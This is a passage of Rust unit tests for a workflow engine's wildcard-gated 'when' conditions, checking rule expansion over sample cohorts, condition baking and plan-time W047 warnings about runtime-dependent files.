        samples = ["s1", "s2"]
        [sample_groups.metadata]
        input_type = "srr"

        [[sample_groups]]
        name = "fastq_cohort"
        samples = ["f1"]

        [[rules]]
        name = "download_sra"
        input = []
        output = ["raw/{sample}/{sample}_1.fastq.gz"]
        when = "wildcard.input_type == 'srr'"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    let mut names: Vec<String> = config.rules.iter().map(|r| r.name.clone()).collect();
    names.sort();
    assert_eq!(
        names,
        vec![
            "download_sra_sra_cohort_s1".to_string(),
            "download_sra_sra_cohort_s2".to_string()
        ],
        "only the SRA-cohort instances survive; the fastq cohort has no input_type binding"
    );
}

#[test]
fn when_group_metadata_key_never_bound_filters_all_instances() {
    // No group declares `input_type` anywhere: every instance's
    // comparison is unbound → false → the rule never enters the DAG.
    let toml = r#"
        [workflow]
        name = "t"

        [[sample_groups]]
        name = "cohort"
        samples = ["s1"]

        [[rules]]
        name = "download_sra"
        input = []
        output = ["raw/{sample}.fq"]
        when = "wildcard.input_type == 'srr'"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    assert!(
        config.rules.is_empty(),
        "an unbound wildcard key in when must filter every instance"
    );
}

#[test]
fn when_pair_metadata_key_filters_instances() {
    // Pair metadata keys participate in when evaluation the same way
    // group metadata does.
    let toml = r#"
        [workflow]
        name = "t"

        [[pairs]]
        pair_id = "p1"
        experiment = "e1"
        control = "c1"
        [pairs.metadata]
        source = "sra"

        [[pairs]]
        pair_id = "p2"
        experiment = "e2"

        [[rules]]
        name = "sra_step"
        input = ["reads/{pair_id}.fq"]
        output = ["out/{pair_id}.sra.txt"]
        when = "wildcard.source == 'sra'"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    let mut names: Vec<String> = config.rules.iter().map(|r| r.name.clone()).collect();
    names.sort();
    assert_eq!(names, vec!["sra_step_p1".to_string()]);
}

#[test]
fn when_wildcard_baked_into_kept_instance() {
    // Kept instances bake their per-instance bindings into `when` so
    // the execution-time re-check (no wildcard context there) re-
    // evaluates the same verdict instead of vetoing or re-running.
    let toml = r#"
        [workflow]
        name = "t"

        [[sample_groups]]
        name = "cohort"
        samples = ["s1"]
        [sample_groups.metadata]
        input_type = "srr"

        [[rules]]
        name = "download_sra"
        input = []
        output = ["raw/{sample}.fq"]
        when = "wildcard.input_type == 'srr'"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    assert_eq!(config.rules.len(), 1);
    let baked = config.rules[0].when.as_deref().expect("when survives");
    assert_eq!(baked, "'srr' == 'srr'");
    // And it evaluates true with no wildcard context, so execution
    // never vetoes the kept instance.
    assert!(crate::executor::process::evaluate_condition(
        baked,
        &HashMap::new()
    ));
}

/// Issue #1625 fixture: a runtime flag producer followed by complementary
/// wildcard-gated twins. On a fresh workdir the flag is absent at plan time,
/// so the long twin's `file_exists(...)` term decides false and drops it
/// from the plan — the short twin survives plan time but skips at runtime
/// once the producer writes the flag.
const RUNTIME_FLAG_WILDCARD_WORKFLOW: &str = r#"
[workflow]
name = "runtime-flag"
version = "1.0"

[[sample_groups]]
name = "bam_cohort"
samples = ["S1"]
[sample_groups.metadata]
input_type = "bam"

[[sample_groups]]
name = "fastq_cohort"
samples = ["F1"]
[sample_groups.metadata]
input_type = "fastq"

[[rules]]
name = "resolve_long_contig_mode"
input = []
output = ["results/reference/.long_contig.flag"]
shell = "mkdir -p results/reference && touch {output[0]}"

[[rules]]
name = "gatk_long"
depends_on = ["resolve_long_contig_mode"]
input = []
output = ["results/gatk/{sample}.vcf"]
when = "wildcard.input_type == 'bam' && file_exists('results/reference/.long_contig.flag')"
shell = "mkdir -p results/gatk && touch {output[0]}"

[[rules]]
name = "gatk_short"
depends_on = ["resolve_long_contig_mode"]
input = []
output = ["results/gatk/{sample}.vcf"]
when = "wildcard.input_type == 'bam' && !file_exists('results/reference/.long_contig.flag')"
shell = "mkdir -p results/gatk && touch {output[0]}"
"#;

#[test]
fn wildcard_when_runtime_flag_drop_records_w047() {
    let dir = tempfile::tempdir().unwrap();
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(&wf, RUNTIME_FLAG_WILDCARD_WORKFLOW).unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(names.contains(&"resolve_long_contig_mode"), "{names:?}");
    assert!(names.contains(&"gatk_short_bam_cohort_S1"), "{names:?}");
    assert!(
        !names.contains(&"gatk_long_bam_cohort_S1"),
        "missing flag must still drop the plan-time long twin: {names:?}"
    );

    assert_eq!(
        config.plan_warnings.len(),
        1,
        "exactly the runtime-dependent drop warns: {:#?}",
        config.plan_warnings
    );
    let warning = &config.plan_warnings[0];
    assert_eq!(warning.code, "W047");
    assert_eq!(warning.rule, "gatk_long");
    assert_eq!(
        warning
            .wildcard_context
            .get("input_type")
            .map(String::as_str),
        Some("bam")
    );
    assert_eq!(
        warning.condition,
        "wildcard.input_type == 'bam' && file_exists('results/reference/.long_contig.flag')"
    );
    assert_eq!(
        warning.missing_paths,
        vec!["results/reference/.long_contig.flag".to_string()]
    );
    assert_eq!(
        warning.produced_by,
        vec!["resolve_long_contig_mode".to_string()]
    );
    assert!(warning.message.contains("gatk_long"), "{}", warning.message);
    assert!(
        warning.message.contains("wildcard.input_type=\"bam\""),
        "{}",
        warning.message
    );
    assert!(
        warning
            .message
            .contains("results/reference/.long_contig.flag"),
        "{}",
        warning.message
    );
    assert!(
        warning.message.contains("pre-create"),
        "{}",
        warning.message
    );
}

#[test]
fn wildcard_when_runtime_flag_preexisting_schedules_without_warning() {
    let dir = tempfile::tempdir().unwrap();
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(&wf, RUNTIME_FLAG_WILDCARD_WORKFLOW).unwrap();
    std::fs::create_dir_all(dir.path().join("results/reference")).unwrap();
    std::fs::write(dir.path().join("results/reference/.long_contig.flag"), b"").unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(names.contains(&"gatk_long_bam_cohort_S1"), "{names:?}");
    assert!(
        !names.contains(&"gatk_short_bam_cohort_S1"),
        "the present flag closes the short twin at plan time: {names:?}"
    );
    assert!(
        !names.iter().any(|n| n.ends_with("_fastq_cohort_F1")),
        "the non-bam cohort stays pruned by the wildcard gate: {names:?}"
    );
    assert!(
        config.plan_warnings.is_empty(),
        "a pre-existing flag is an ordinary plan-time decision: {:#?}",
        config.plan_warnings
    );
}

#[test]
fn wildcard_when_ordinary_plan_time_pruning_stays_silent() {
    // A wildcard-gated rule dropped for a non-matching wildcard stays
    // silent even when the condition also mentions a missing `file_exists`
    // target — the runtime atom is not what closed the gate.
    let toml = r#"
        [workflow]
        name = "t"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]
        [sample_groups.metadata]
        input_type = "bam"

        [[rules]]
        name = "only_srr"
        input = ["raw/{sample}.fq"]
        output = ["out/{sample}.fq"]
        when = "wildcard.input_type == 'srr'"
        shell = "touch {output[0]}"

        [[rules]]
        name = "srr_with_flag"
        input = ["raw/{sample}.fq"]
        output = ["flag/{sample}.fq"]
        when = "wildcard.input_type == 'srr' && file_exists('missing.flag')"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    assert!(config.rules.is_empty(), "both rules must be pruned");
    assert!(
        config.plan_warnings.is_empty(),
        "ordinary wildcard pruning must not warn: {:#?}",
        config.plan_warnings
    );
}

#[test]
fn wildcard_when_mixed_negation_reports_only_positive_missing_paths() {
    let dir = tempfile::tempdir().unwrap();
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "mixed-negation"

        [[sample_groups]]
        name = "bam_cohort"
        samples = ["S1"]
        [sample_groups.metadata]
        input_type = "bam"

        [[rules]]
        name = "producer_a"
        input = []
        output = ["flags/a.flag"]
        shell = "mkdir -p flags && touch {output[0]}"

        [[rules]]
        name = "producer_b"
        input = []
        output = ["flags/b.flag"]
        shell = "mkdir -p flags && touch {output[0]}"

        [[rules]]
        name = "gated"
        input = ["flags/a.flag", "flags/b.flag"]
        output = ["out/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && !file_exists('flags/a.flag') && file_exists('flags/b.flag')"
        shell = "mkdir -p out && touch {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.plan_warnings.len(),
        1,
        "only the positively-caused missing path warns: {:#?}",
        config.plan_warnings
    );
    let warning = &config.plan_warnings[0];
    assert_eq!(warning.rule, "gated");
    assert_eq!(
        warning.missing_paths,
        vec!["flags/b.flag".to_string()],
        "missing negated target must not be reported as missing"
    );
    assert_eq!(warning.produced_by, vec!["producer_b".to_string()]);
    assert!(
        warning.suggestion.contains("flags/b.flag"),
        "{}",
        warning.suggestion
    );
    assert!(
        !warning.suggestion.contains("flags/a.flag"),
        "remediation must not ask to pre-create a negated target: {}",
        warning.suggestion
    );
    assert!(
        warning.message.contains("pre-create 'flags/b.flag'"),
        "{}",
        warning.message
    );
    assert!(
        !warning.message.contains("pre-create 'flags/a.flag'"),
        "{}",
        warning.message
    );
    assert!(
        config.rules.iter().all(|r| r.name != "gated_bam_cohort_S1"),
        "the instance is still dropped from the plan"
    );

    // Pre-creating the negated target closes the gate: ordinary plan-time
    // pruning, silent, and no misleading remediation.
    std::fs::create_dir_all(dir.path().join("flags")).unwrap();
    std::fs::write(dir.path().join("flags/a.flag"), b"").unwrap();
    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert!(
        config.plan_warnings.is_empty(),
        "a decided drop is silent: {:#?}",
        config.plan_warnings
    );
    assert!(config.rules.iter().all(|r| r.name != "gated_bam_cohort_S1"));

    // Instead pre-creating the positive target opens the gate; the negated
    // target being absent is the intended state and is never reported.
    std::fs::remove_file(dir.path().join("flags/a.flag")).unwrap();
    std::fs::write(dir.path().join("flags/b.flag"), b"").unwrap();
    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert!(
        config.plan_warnings.is_empty(),
        "a kept instance never warns: {:#?}",
        config.plan_warnings
    );
    assert!(
        config.rules.iter().any(|r| r.name == "gated_bam_cohort_S1"),
        "positive target present admits the instance"
    );
}

#[test]
fn wildcard_when_runtime_reader_reports_expanded_path_and_producer() {
    let dir = tempfile::tempdir().unwrap();
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "expanded-reader"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[rules]]
        name = "counts_producer"
        input = []
        output = ["issue1625_counts/S1.txt"]
        shell = "mkdir -p issue1625_counts && printf 'a\\nb\\n' > {output[0]}"

        [[rules]]
        name = "counts_consumer"
        input = ["issue1625_counts/S1.txt"]
        output = ["selected/{sample}.txt"]
        when = "wildcard.sample == 'S1' && file_exists('gate.flag') && wc_lines('issue1625_counts/{sample}.txt') > 100"
        shell = "mkdir -p selected && touch {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.plan_warnings.len(), 1, "{:#?}", config.plan_warnings);
    let warning = &config.plan_warnings[0];
    assert_eq!(warning.rule, "counts_consumer");
    assert_eq!(
        warning.missing_paths,
        vec![
            "gate.flag".to_string(),
            "issue1625_counts/S1.txt".to_string()
        ],
        "runtime reader path must be expanded to the concrete instance"
    );
    assert_eq!(
        warning.produced_by,
        vec!["counts_producer".to_string()],
        "producer attribution must match the concrete expanded path"
    );
    assert_eq!(
        warning.wildcard_context.get("sample").map(String::as_str),
        Some("S1"),
        "{:#?}",
        warning.wildcard_context
    );
    assert!(
        warning.suggestion.contains("issue1625_counts/S1.txt")
            && !warning.suggestion.contains("{sample}"),
        "suggestion must name the concrete path: {}",
        warning.suggestion
    );
}

#[test]
fn wildcard_when_pending_wildcard_output_defers_and_warns() {
    // A stale previous-run file at a concrete path matching this run's
    // WILDCARDED producer output (`counts/{sample}.txt`) is pending, so the
    // runtime reader defers (W047) instead of trusting the stale value.
    let dir = tempfile::tempdir().unwrap();
    let counts_dir = dir.path().join("counts");
    std::fs::create_dir_all(&counts_dir).unwrap();
    let stale = counts_dir.join("S1.txt");
    std::fs::write(&stale, "old\n").unwrap();
    let counts_dir_str = counts_dir.display().to_string();
    let concrete_pattern = counts_dir.join("{sample}.txt").display().to_string();
    let out_pattern = dir
        .path()
        .join("selected")
        .join("{sample}.txt")
        .display()
        .to_string();
    let tompl = r#"
        [workflow]
        name = "pending-wildcard"

        [config]
        counts_dir = "__COUNTS_DIR__"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[rules]]
        name = "counts_producer"
        input = []
        output = ["{config.counts_dir}/{sample}.txt"]
        shell = "echo x > {output[0]}"

        [[rules]]
        name = "counts_consumer"
        input = ["{config.counts_dir}/{sample}.txt"]
        output = ["__OUT__"]
        when = "wildcard.sample == 'S1' && wc_lines('__PATTERN__') > 100"
        shell = "echo y > {output[0]}"
    "#;
    let toml = tompl
        .replace("__COUNTS_DIR__", &counts_dir_str)
        .replace("__PATTERN__", &concrete_pattern)
        .replace("__OUT__", &out_pattern);
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(&wf, toml).unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.plan_warnings.len(), 1, "{:#?}", config.plan_warnings);
    let warning = &config.plan_warnings[0];
    assert_eq!(warning.rule, "counts_consumer");
    assert_eq!(
        warning.missing_paths,
        vec![stale.display().to_string()],
        "pending wildcarded output must match the concrete stale path"
    );
    assert_eq!(warning.produced_by, vec!["counts_producer".to_string()]);
}

#[test]
fn wildcard_when_template_pending_does_not_overmatch_non_instances() {
    // Issue #1625 review: a producer output `out/{sample}.txt` with domain
    // only S1 must NOT make `out/summary.txt` pending (raw template
    // `{sample}` would match `summary`), and must not attribute a missing
    // `out/summary.txt` to the producer.
    let dir = tempfile::tempdir().unwrap();
    let out_dir = dir.path().join("out");
    std::fs::create_dir_all(&out_dir).unwrap();
    let summary = out_dir.join("summary.txt");
    std::fs::write(&summary, "a\nb\n").unwrap();
    let stale_instance = out_dir.join("S1.txt");
    std::fs::write(&stale_instance, "a\nb\n").unwrap();
    let missing_summary = out_dir.join("summary_missing.txt");
    let pattern = out_dir.join("{sample}.txt").display().to_string();
    let summary_str = summary.display().to_string();
    let missing_summary_str = missing_summary.display().to_string();
    let stale_instance_str = stale_instance.display().to_string();
    let tompl = r#"
        [workflow]
        name = "template-overmatch"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]
        [sample_groups.metadata]
        input_type = "bam"

        [[rules]]
        name = "producer"
        input = []
        output = ["__PATTERN__"]
        shell = "echo x > {output[0]}"

        [[rules]]
        name = "summary_reader"
        input = ["raw/{sample}.fq"]
        output = ["check/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && wc_lines('__SUMMARY__') > 100"
        shell = "touch {output[0]}"

        [[rules]]
        name = "summary_missing"
        input = ["raw2/{sample}.fq"]
        output = ["check2/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && file_exists('__MISSING_SUMMARY__')"
        shell = "touch {output[0]}"

        [[rules]]
        name = "instance_stale"
        input = ["raw3/{sample}.fq"]
        output = ["check3/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && wc_lines('__PATTERN__') > 100"
        shell = "touch {output[0]}"

        [[rules]]
        name = "level_summary"
        input = []
        output = ["level.txt"]
        when = "wc_lines('__SUMMARY__') > 100"
        shell = "touch {output[0]}"

        [[rules]]
        name = "level_instance"
        input = []
        output = ["level2.txt"]
        when = "wc_lines('__STALE_INSTANCE__') > 100"
        shell = "touch {output[0]}"
    "#;
    let toml = tompl
        .replace("__PATTERN__", &pattern)
        .replace("__SUMMARY__", &summary_str)
        .replace("__MISSING_SUMMARY__", &missing_summary_str)
        .replace("__STALE_INSTANCE__", &stale_instance_str);
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(&wf, toml).unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();

    // summary.txt is NOT a concrete instance output: ordinary stale pruning
    // stays silent. The missing summary path warns as ordinary missing with
    // no producer attribution. Only the real S1 instance is pending.
    assert!(
        config
            .plan_warnings
            .iter()
            .all(|w| w.rule != "summary_reader"),
        "non-instantiated name must not be treated as pending: {:#?}",
        config.plan_warnings
    );
    let missing_warning = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "summary_missing")
        .expect("missing summary must still warn");
    assert_eq!(
        missing_warning.missing_paths,
        vec![missing_summary_str.clone()]
    );
    assert!(
        missing_warning.produced_by.is_empty(),
        "non-instantiated path must not be attributed to producer: {:#?}",
        missing_warning
    );
    let stale_warning = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "instance_stale")
        .expect("real pending instance must warn");
    assert_eq!(
        stale_warning.missing_paths,
        vec![stale_instance.display().to_string()]
    );
    assert_eq!(stale_warning.produced_by, vec!["producer".to_string()]);
    assert!(
        stale_warning.message.contains("pending output path(s)"),
        "{}",
        stale_warning.message
    );
    assert!(
        !stale_warning.message.contains("pre-create") && !stale_warning.message.contains("touch"),
        "pending output wording must not suggest pre-creating it: {}",
        stale_warning.message
    );
    assert!(
        stale_warning
            .suggestion
            .contains("placeholder files for pending output"),
        "{}",
        stale_warning.suggestion
    );
    assert!(
        !stale_warning.suggestion.contains("pre-create")
            && !stale_warning.suggestion.contains("touch"),
        "{}",
        stale_warning.suggestion
    );

    // Rule-level pending semantics: concrete S1 output stays pending
    // (deferred true), while the template-matched summary is decided from
    // its stale content (2 lines > 100 is false).
    let level_summary = config.get_rule("level_summary").expect("kept");
    assert!(
        config.when_condition_false(level_summary, &HashMap::new()),
        "non-pending stale summary must decide false"
    );
    let level_instance = config.get_rule("level_instance").expect("kept");
    assert!(
        !config.when_condition_false(level_instance, &HashMap::new()),
        "real concrete pending instance must defer"
    );
    assert!(config.rules.iter().any(|r| r.name == "level_instance"));
}

#[test]
fn wildcard_when_negated_runtime_reader_reports_stale_pending() {
    // Issue #1625 review: a stale pending output read under `!` must still
    // emit W047 with pending-output wording (not pre-create); a missing
    // negated runtime file that is not pending stays unreported.
    let dir = tempfile::tempdir().unwrap();
    let counts = dir.path().join("counts.txt");
    std::fs::write(&counts, "x\n".repeat(150)).unwrap();
    let flag = dir.path().join("flag2");
    let gate = dir.path().join("gate.flag");
    let absent = dir.path().join("absent.txt");
    let counts_str = counts.display().to_string();
    let flag_str = flag.display().to_string();
    let gate_str = gate.display().to_string();
    let absent_str = absent.display().to_string();
    let tompl = r#"
        [workflow]
        name = "negated-stale"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]
        [sample_groups.metadata]
        input_type = "bam"

        [[rules]]
        name = "producer"
        input = []
        output = ["__COUNTS__"]
        shell = "echo stale > {output[0]}"

        [[rules]]
        name = "negated_reader"
        input = ["raw/{sample}.fq"]
        output = ["check/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && !(wc_lines('__COUNTS__') > 100)"
        shell = "touch {output[0]}"

        [[rules]]
        name = "mixed_reader"
        input = ["raw2/{sample}.fq"]
        output = ["check2/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && file_exists('__FLAG__') && !(wc_lines('__COUNTS__') > 100)"
        shell = "touch {output[0]}"

        [[rules]]
        name = "negated_missing_reader"
        input = ["raw3/{sample}.fq"]
        output = ["check3/{sample}.txt"]
        when = "wildcard.input_type == 'bam' && file_exists('__GATE__') && !(wc_lines('__ABSENT__') > 100)"
        shell = "touch {output[0]}"
    "#;
    let toml = tompl
        .replace("__COUNTS__", &counts_str)
        .replace("__FLAG__", &flag_str)
        .replace("__GATE__", &gate_str)
        .replace("__ABSENT__", &absent_str);
    let wf = dir.path().join("wf.oxoflow");
    std::fs::write(&wf, toml).unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.plan_warnings.len(), 3, "{:#?}", config.plan_warnings);

    let negated = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "negated_reader")
        .expect("negated stale pending reader must warn");
    assert_eq!(negated.missing_paths, vec![counts_str.clone()]);
    assert_eq!(negated.produced_by, vec!["producer".to_string()]);
    assert!(
        negated.message.contains("pending output path(s)"),
        "{}",
        negated.message
    );
    assert!(
        !negated.message.contains("pre-create") && !negated.message.contains("touch"),
        "{}",
        negated.message
    );
    assert!(
        !negated.suggestion.contains("pre-create") && !negated.suggestion.contains("touch"),
        "{}",
        negated.suggestion
    );

    let mixed = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "mixed_reader")
        .expect("mixed missing + stale pending reader must warn");
    assert_eq!(
        mixed.missing_paths,
        vec![flag_str.clone(), counts_str.clone()]
    );
    assert_eq!(mixed.produced_by, vec!["producer".to_string()]);
    assert!(
        mixed.message.contains("pending output path(s)"),
        "{}",
        mixed.message
    );
    assert!(
        mixed.suggestion.contains(&format!("touch {flag_str}")),
        "ordinary missing path remediation: {}",
        mixed.suggestion
    );
    assert!(
        !mixed.suggestion.contains(&format!("touch {counts_str}")),
        "pending output must not get touch remediation: {}",
        mixed.suggestion
    );

    let missing_reader = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "negated_missing_reader")
        .expect("missing positive gate still warns");
    assert_eq!(
        missing_reader.missing_paths,
        vec![gate_str.clone()],
        "negated missing runtime reader must not be reported: {:#?}",
        missing_reader
    );

    // Pre-creating flag2 removes the ordinary missing path, but the stale
    // pending reader under `!` still drops and warns (not silent).
    std::fs::write(&flag, b"").unwrap();
    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.expand_wildcards().unwrap();
    let mixed_after = config
        .plan_warnings
        .iter()
        .find(|w| w.rule == "mixed_reader")
        .expect("stale pending reader still warns after flag pre-create");
    assert_eq!(mixed_after.missing_paths, vec![counts_str.clone()]);
    assert_eq!(mixed_after.produced_by, vec!["producer".to_string()]);
    assert!(mixed_after.message.contains("pending output path(s)"));
    assert!(
        !mixed_after.suggestion.contains("pre-create") && !mixed_after.suggestion.contains("touch"),
        "{}",
        mixed_after.suggestion
    );
}

#[test]
fn wildcard_when_meta_context_distinguishes_drops() {
    let (_dir, workflow_path) = metadata_workflow(
        "sample\tinput_type\nS1\tbam\nS2\trna\n",
        r#"
        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "meta_gated"
        input = ["raw/{sample}.fq"]
        output = ["out/{sample}.fq"]
        when = "file_exists('missing.flag') && ({meta.input_type} == 'bam' || {meta.input_type} == 'rna')"
        shell = "touch {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.plan_warnings.len(),
        2,
        "distinct meta-selected drops must not collapse: {:#?}",
        config.plan_warnings
    );
    let values: Vec<&str> = config
        .plan_warnings
        .iter()
        .filter_map(|w| w.meta_context.get("input_type").map(String::as_str))
        .collect();
    assert!(
        values.contains(&"bam") && values.contains(&"rna"),
        "{values:?}"
    );
    for warning in &config.plan_warnings {
        assert_eq!(warning.rule, "meta_gated");
        assert!(
            warning.wildcard_context.is_empty(),
            "no wildcard.* reference in the condition: {:#?}",
            warning.wildcard_context
        );
        assert_eq!(warning.missing_paths, vec!["missing.flag".to_string()]);
        let value = warning.meta_context.get("input_type").unwrap();
        assert!(
            warning
                .message
                .contains(&format!("meta.input_type={value:?}")),
            "{}",
            warning.message
        );
        assert!(
            warning.suggestion.contains("missing.flag"),
            "{}",
            warning.suggestion
        );
    }
}

#[test]
fn wildcard_when_plan_warnings_dedupe_and_cap() {
    // Identical warnings (same condition/paths/context) collapse to one.
    let dedupe_toml = r#"
        [workflow]
        name = "dedupe"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[rules]]
        name = "gated"
        input = ["raw/{sample}.fq"]
        output = ["out/{sample}.fq"]
        when = "wildcard.group != '' && file_exists('missing.flag')"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(dedupe_toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.plan_warnings.len(),
        1,
        "identical drops dedupe by full content: {:#?}",
        config.plan_warnings
    );

    // Distinct per-instance warnings are capped at MAX_PLAN_WARNINGS.
    let samples = (0..105)
        .map(|i| format!("\"S{i}\""))
        .collect::<Vec<_>>()
        .join(", ");
    let cap_toml = format!(
        r#"
        [workflow]
        name = "cap"

        [[sample_groups]]
        name = "cohort"
        samples = [{samples}]

        [[rules]]
        name = "gated"
        input = ["raw/{{sample}}.fq"]
        output = ["out/{{sample}}.fq"]
        when = "wildcard.sample != '' && file_exists('missing.flag')"
        shell = "touch {{output[0]}}"
    "#
    );
    let mut config = WorkflowConfig::parse(&cap_toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.plan_warnings.len(),
        MAX_PLAN_WARNINGS,
        "warning list must be capped"
    );
}

#[test]
fn bake_wildcard_when_resolves_bindings_by_position() {
    let mut combo = crate::wildcard::WildcardValues::new();
    combo.insert("input_type".to_string(), "srr".to_string());
    combo.insert("control".to_string(), String::new());
    combo.insert("feature".to_string(), "on".to_string());

    // Comparison operands (either side) become quoted literals.
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("wildcard.input_type == 'srr'", &combo),
        "'srr' == 'srr'"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("'srr' != wildcard.input_type", &combo),
        "'srr' != 'srr'"
    );
    // Bare truthiness becomes true/false literals (handles `!`).
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("wildcard.feature", &combo),
        "true"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("!wildcard.feature", &combo),
        "!true"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("wildcard.control == ''", &combo),
        "'' == ''"
    );
    // Mixed with config predicates and unbound keys (left untouched:
    // strict unbound→false at execution matches the expansion verdict).
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("config.gate && wildcard.input_type == 'srr'", &combo),
        "config.gate && 'srr' == 'srr'"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when(
            "wildcard.input_type == 'srr' || wildcard.unbound_key == 'x'",
            &combo
        ),
        "'srr' == 'srr' || wildcard.unbound_key == 'x'"
    );
    // Every baked kept-instance form re-evaluates true with no context:
    // a `!=` form survives expansion only when the value differs from
    // the literal, and `!wildcard.feature` only when the value is falsy
    // (both baking to true forms, checked below). The config gate keeps
    // its own semantics.
    let mut fastq = crate::wildcard::WildcardValues::new();
    fastq.insert("input_type".to_string(), "fastq".to_string());
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("'srr' != wildcard.input_type", &fastq),
        "'srr' != 'fastq'"
    );
    let mut off = crate::wildcard::WildcardValues::new();
    off.insert("feature".to_string(), String::new()); // falsy → kept
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("!wildcard.feature", &off),
        "!false"
    );
    let empty = HashMap::new();
    for baked in [
        "'srr' == 'srr'",
        "'srr' != 'fastq'",
        "true",
        "!false",
        "'' == ''",
    ] {
        assert!(
            crate::executor::process::evaluate_condition(baked, &empty),
            "baked form {baked:?} must re-evaluate true for a kept instance"
        );
    }
    let mut config = HashMap::new();
    config.insert("gate".to_string(), toml::Value::Boolean(true));
    assert!(crate::executor::process::evaluate_condition(
        "config.gate && 'srr' == 'srr'",
        &config
    ));
    config.insert("gate".to_string(), toml::Value::Boolean(false));
    assert!(!crate::executor::process::evaluate_condition(
        "config.gate && 'srr' == 'srr'",
        &config
    ));
}

#[test]
fn bake_wildcard_when_handles_braced_tokens_as_whole_operands() {
    let mut combo = crate::wildcard::WildcardValues::new();
    combo.insert("input_type".to_string(), "srr".to_string());
    combo.insert("feature".to_string(), "on".to_string());
    let mut fastq = crate::wildcard::WildcardValues::new();
    fastq.insert("input_type".to_string(), "fastq".to_string());
    let mut off = crate::wildcard::WildcardValues::new();
    off.insert("feature".to_string(), String::new());

    // Braced comparison operands (either side) become quoted literals and
    // the braces are consumed, not left behind as `{'srr'}`.
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("{wildcard.input_type} == 'srr'", &combo),
        "'srr' == 'srr'"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("'srr' != {wildcard.input_type}", &fastq),
        "'srr' != 'fastq'"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("{ wildcard.input_type } == 'srr'", &combo),
        "'srr' == 'srr'"
    );
    // Braced truthiness (standalone, negated, falsy).
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("{wildcard.feature}", &combo),
        "true"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("!{wildcard.feature}", &combo),
        "!true"
    );
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("!{wildcard.feature}", &off),
        "!false"
    );
    // Unbound braced token stays exactly as written; a sibling bound token
    // still bakes (the guard must not swallow the rest of the expression).
    assert_eq!(
        WorkflowConfig::bake_wildcard_when("{wildcard.unbound_key} == 'x'", &combo),
        "{wildcard.unbound_key} == 'x'"
    );
    assert_eq!(
